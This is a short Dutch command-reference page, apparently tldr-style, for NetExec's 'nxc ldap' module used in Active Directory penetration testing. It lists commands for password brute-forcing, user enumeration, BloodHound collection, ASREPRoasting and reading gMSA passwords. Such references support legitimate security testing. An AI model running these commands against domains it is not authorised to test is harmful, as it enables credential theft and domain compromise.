# nxc ldap

> Voer pentests uit op Windows Active Directory-domeinen via LDAP en buit ze uit.
> Meer informatie: <https://www.netexec.wiki/ldap-protocol/authentication>.

- Zoek naar geldige domeininloggegevens door elke combinatie uit de opgegeven lijsten met gebruikersnamen en wachtwoorden uit te proberen:

`nxc ldap {{192.168.178.2}} {{[-u|--username]}} {{pad/naar/gebruikersnamen.txt}} {{[-p|--password]}} {{pad/naar/wachtwoorden.txt}}`

- Inventariseer actieve domeingebruikers:

`nxc ldap {{192.168.178.2}} {{[-u|--username]}} {{gebruikersnaam}} {{[-p|--password]}} {{wachtwoord}} --active-users`

- Verzamel gegevens over het doeldomein en importeer deze automatisch in BloodHound:

`nxc ldap {{192.168.178.2}} {{[-u|--username]}} {{gebruikersnaam}} {{[-p|--password]}} {{wachtwoord}} --bloodhound {{[-c|--collection]}} {{All}}`

- Probeer AS_REP-berichten voor de opgegeven gebruiker te verzamelen om een ASREPRoasting-aanval uit te voeren:

`nxc ldap {{192.168.178.2}} {{[-u|--username]}} {{gebruikersnaam}} {{[-p|--password]}} '' --asreproast {{pad/naar/uitvoer.txt}}`

- Probeer de wachtwoorden van group managed service accounts op het domein te achterhalen:

`nxc ldap {{192.168.178.2}} {{[-u|--username]}} {{gebruikersnaam}} {{[-p|--password]}} {{wachtwoord}} --gmsa`
